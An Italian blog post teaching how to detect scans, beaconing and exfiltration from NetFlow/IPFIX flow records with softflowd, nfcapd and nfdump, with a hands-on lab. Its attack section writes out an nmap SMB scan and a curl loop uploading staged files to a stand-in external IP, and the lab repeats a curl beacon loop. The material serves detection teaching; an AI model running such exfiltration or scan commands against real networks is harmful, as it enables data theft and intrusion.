---
title: "NetFlow e IPFIX: rilevare attacchi dai flow record"
description: "Quando non puoi (o non vuoi) catturare ogni pacchetto, i flow record raccontano chi parla con chi, quanto e per quanto tempo. Come funzionano esportatori e collector, cosa si vede con nfdump e come campionamento e timeout cambiano ciò che puoi rilevare."
slug: "netflow-ipfix-flow-analysis"
date: 2026-12-01T09:00:00+02:00
lastmod: 2026-12-01T09:00:00+02:00
categories:
    - Security
    - Networking
tags:
    - Network Security
    - Packet Analysis
    - Linux
    - Attacks
keywords:
    - NetFlow
    - IPFIX
    - flow record
    - nfdump
    - softflowd
    - campionamento
image: "cover.png"
toc: true
math: true
links:
  - title: "RFC 7011 — IPFIX Protocol Specification"
    description: Il protocollo standard IETF per l'esportazione dei flow record.
    website: https://www.rfc-editor.org/rfc/rfc7011
  - title: "RFC 3954 — Cisco NetFlow Version 9"
    description: Il formato template-based da cui deriva IPFIX.
    website: https://www.rfc-editor.org/rfc/rfc3954
  - title: "RFC 5470 — IPFIX Architecture"
    description: Architettura di observation point, metering process, exporter e collector.
    website: https://www.rfc-editor.org/rfc/rfc5470
  - title: "nfdump — repository ufficiale"
    description: Suite open source per raccogliere e interrogare flow NetFlow/IPFIX.
    website: https://github.com/phaag/nfdump
---

## Perché conta

Un pcap completo risponde a tutto, ma costa: su un uplink da 10 Gbit/s sono oltre 1 GB al secondo. Nessuno li tiene per mesi. I **flow record** sono il compromesso: per ogni conversazione si conserva una riga di metadati (5-tuple, byte, pacchetti, flag TCP, timestamp) e si butta il payload. Un record pesa circa 50–100 byte, quindi la stessa rete produce megabyte al minuto invece di gigabyte.

Per la sicurezza questo basta per molto: scansioni, beaconing, esfiltrazione, DDoS e movimento laterale sono tutti *pattern di comportamento*, non di contenuto. E funziona anche con il traffico cifrato, dove la DPI non vede nulla (vedi [Zeek]({{< relref "post/zeek-network-security-monitoring" >}}) per il lato log applicativo e [Egress filtering]({{< relref "post/egress-filtering-data-exfiltration" >}}) per la policy in uscita).

## Come funziona

L'architettura di RFC 5470 ha tre ruoli: il **metering process** (sul router, switch o su un sensore Linux) aggrega i pacchetti in flow; l'**exporter** invia i record via UDP; il **collector** li salva e li interroga.

```mermaid
flowchart LR
    P[Pacchetti sull'interfaccia] --> M[Metering process<br/>cache dei flow]
    M -->|timeout attivo/inattivo<br/>o FIN/RST| E[Exporter]
    E -->|IPFIX su UDP 4739<br/>template + data record| C[Collector nfcapd]
    C --> S[(Storage a rotazione)]
    S --> Q[nfdump / SIEM / alert]
```

Un flow è l'insieme dei pacchetti con la stessa 5-tuple (IP sorgente/destinazione, porte, protocollo) osservati nello stesso intervallo. Il record viene esportato quando:

- il flow è **inattivo** da `inactive_timeout` (tipico 15–30 s) oppure termina con FIN/RST;
- il flow è attivo da più di `active_timeout` (tipico 60–300 s): una sessione lunga genera più record.

Questi timeout contano per la sicurezza: un'esfiltrazione lenta di ore appare come tanti record piccoli e un beacon ogni 60 s come tanti flow brevi identici.

Per reti veloci l'exporter usa il **campionamento** 1 pacchetto ogni $N$ (RFC 5476). La probabilità che un flow di $n$ pacchetti sia visto almeno una volta è:

$$P_{\text{visto}} = 1-\left(1-\frac{1}{N}\right)^{n}$$

Con $N=1000$ una scansione SYN da 1 pacchetto per porta ha $P\approx 0{,}1\%$ di essere vista: sparisce. Un flood da 10⁶ pacchetti ha $P\approx 1$. Il campionamento è quindi ottimo per i volumetrici e cieco per i flow piccoli.

## L'attacco (e come appare nei flow)

Un host compromesso fa ricognizione interna e poi esfiltra. Lato attaccante:

```bash
# scansione orizzontale di una /24 sulla porta SMB
nmap -sS -p 445 -T4 --min-rate 500 10.0.20.0/24

# esfiltrazione lenta, chunk da 1 MB ogni minuto
while read -r chunk; do
  curl -s -T "$chunk" https://203.0.113.50/up/
  sleep 60
done < <(ls /tmp/stage/*)
```

Sul sensore Linux basta `softflowd` per generare i record, e `nfcapd` per raccoglierli:

```bash
softflowd -i eth0 -n 127.0.0.1:2055 -v 10 -t maxlife=300 -t expint=15
nfcapd -w -D -l /var/cache/nfdump -p 2055 -t 300
```

Poi si interroga. La scansione orizzontale è un'unica sorgente con tanti flow da 1 pacchetto verso destinazioni diverse, la stessa porta e nessuna risposta completa:

```bash
# sorgenti con più di 100 destinazioni distinte su 445
nfdump -R /var/cache/nfdump -q -A srcip -s srcip/flows \
  'proto tcp and dst port 445 and packets < 3' -n 10

# beaconing: stesso client, stessa destinazione, tanti flow piccoli
nfdump -R /var/cache/nfdump -q -A srcip,dstip,dstport \
  -o 'fmt:%sa %da %dp %fl %byt' 'dst port 443 and bytes < 5000' | sort -k4 -nr | head

# esfiltrazione: i primi 10 per byte in uscita verso Internet
nfdump -R /var/cache/nfdump -s dstip/bytes -n 10 \
  'src net 10.0.0.0/8 and not dst net 10.0.0.0/8'
```

Un indicatore robusto per il beaconing è la regolarità: se $t_i$ sono gli istanti di inizio dei flow di una coppia, il coefficiente di variazione $\mathrm{CV}=\sigma/\mu$ degli intervalli tende a 0 per un beacon con poco jitter e supera 1 per traffico umano.

## La difesa

Tre mosse: esportare ovunque serva, scegliere timeout e sampling coerenti con ciò che vuoi vedere, trasformare le query in allarmi. Esportazione da un router Linux con nftables non ne ha bisogno, ma il collector va protetto: UDP non autenticato è falsificabile, quindi si accettano record solo dagli exporter noti.

```text {hl_lines=[3,4,7]}
table inet flowcollector {
  chain input {
    type filter hook input priority 0; policy drop;
    ip saddr { 10.0.0.1, 10.0.0.2 } udp dport 2055 accept
    ct state established,related accept
    iifname "lo" accept
    ip saddr 10.0.99.0/24 tcp dport 22 accept
  }
}
```

Sul router Cisco IOS-XE l'esportazione IPFIX/Flexible NetFlow con campionamento esplicito:

```text {hl_lines=[2,6,9]}
flow exporter FE-SEC
 destination 10.0.99.10
 transport udp 2055
 export-protocol ipfix
flow monitor FM-SEC
 exporter FE-SEC
 cache timeout active 60
 cache timeout inactive 15
 record netflow ipv4 original-input
interface GigabitEthernet0/0/1
 ip flow monitor FM-SEC input
```

Regole pratiche:

- **Active timeout breve** (60 s) per vedere in fretta le esfiltrazioni lunghe.
- **Niente sampling** sui bordi dove il traffico lo permette; sampling alto solo sui link core per i volumetrici.
- **Esporta anche l'uscita**, non solo l'ingresso, o perderai metà delle conversazioni.
- Invia gli alert (scan, top talker, beacon) al [SIEM]({{< relref "post/siem-log-correlation" >}}) e correlali con DNS e autenticazione.
- Sincronizza gli orologi ([NTP sicuro]({{< relref "post/ntp-security-nts" >}})): senza timestamp coerenti la correlazione tra exporter è inutile.

Limiti onesti: i flow non dicono *cosa* è stato trasferito, non vedono il traffico che non attraversa un punto di osservazione e sono inutili per un attaccante che resta sotto soglia. Si affiancano a Zeek e a Suricata, non li sostituiscono.

## Lab

Con containerlab o due namespace Linux: `client` (10.0.20.5), `server` (10.0.20.10) e un bridge con `softflowd` + `nfcapd`.

1. Genera una scansione orizzontale con `nmap` su 10.0.20.0/24 porta 445 e trova la sorgente con `nfdump`.
2. Imposta `softflowd` con sampling 1:100 (`-s 100`) e ripeti: quanti target vedi ancora? Confronta con $1-(1-1/N)^n$.
3. Simula un beacon con `while true; do curl -s https://203.0.113.50/; sleep 30; done` e calcola il CV degli intervalli.

{{< rawhtml >}}
<details><summary>Soluzione</summary>

<p><b>1.</b> <code>nfdump -R /var/cache/nfdump -A srcip -s srcip/flows 'dst port 445'</code> mostra <code>10.0.20.5</code> con ~254 flow, quasi tutti con 1 o 2 pacchetti e flag <code>S</code> o <code>.A..RS.</code>.</p>

<p><b>2.</b> Ogni flow ha <code>n=1</code> pacchetto SYN: la probabilità di campionarlo è $1/N = 1\%$, quindi su 254 host ne vedi ~2–3. La scansione sembra quasi invisibile: è il punto cieco del campionamento sui flow piccoli. Soluzione: sampling 1:1 sul perimetro, oppure rilevare le scansioni con IDS ([Port scanning]({{< relref "post/port-scanning-nmap-detection" >}})).</p>

<p><b>3.</b> Gli intervalli sono ~30 s ± pochi decimi: $\mu\approx 30$, $\sigma<1$, quindi $\mathrm{CV}<0{,}05$. Traffico umano ha CV tipicamente &gt; 1. Un CV così basso su una coppia fissa verso un IP esterno è un candidato C2 da investigare.</p>

</details>
{{< /rawhtml >}}

## Conclusione

I flow record sono la telecamera a bassa risoluzione della rete: non leggono le targhe, ma mostrano chi passa, quando e quanto. Sono economici, tengono mesi di storico, funzionano sul traffico cifrato e coprono il punto cieco di chi cattura solo i pacchetti sospetti. Il prezzo è la risoluzione: scegli bene timeout e sampling, proteggi il collector e usa i flow per generare ipotesi che poi verifichi con Zeek, Suricata o un pcap mirato.

**Prossimo nella serie:** nuovi approfondimenti in arrivo · [Torna alla roadmap]({{< relref "post/network-security-roadmap" >}})
